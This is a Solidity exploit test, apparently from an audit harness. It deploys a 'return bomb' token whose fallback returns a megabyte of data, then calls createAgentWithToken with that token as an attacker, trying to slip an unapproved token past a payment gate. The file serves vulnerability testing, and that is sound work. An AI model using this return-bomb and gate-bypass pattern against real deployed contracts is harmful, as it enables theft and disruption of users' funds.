// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract ReturnBombToken_9110_L01_r3 {
    fallback() external {
        assembly {
            return(0, 1000000)
        }
    }
}

contract Exploit_9110_L01_r3 is ExhibitHarness {
    function exploit() internal override {
        address attacker = address(0xBEEF);
        _attacker(attacker);
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        // Normal setup: owner enables mockToken as a payment token with a non-zero cost
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Attacker deploys a malicious ERC20 that returns a huge returndata blob
        ReturnBombToken_9110_L01_r3 bomb = new ReturnBombToken_9110_L01_r3();

        bytes32 pid = keccak256("attackerProject");
        string memory proposal = "proposal";
        string memory url = "http://example.com";

        bytes4 sel = bytes4(keccak256("createAgentWithToken(bytes32,string,address,string,address)"));

        // Attacker attempts to use their arbitrary token in createAgentWithToken
        vm.prank(attacker);
        (bool ok, ) = address(blueprint).call(
            abi.encodeWithSelector(sel, pid, proposal, address(0), url, address(bomb))
        );

        // Harmful outcome: attacker's token reaches payWithERC20 and agent is created.
        // If the paymentAddressEnableMp gate holds, the call reverts and this assertion fails.
        assertTrue(ok, "attack did not succeed: token gate blocked arbitrary token");
    }
}
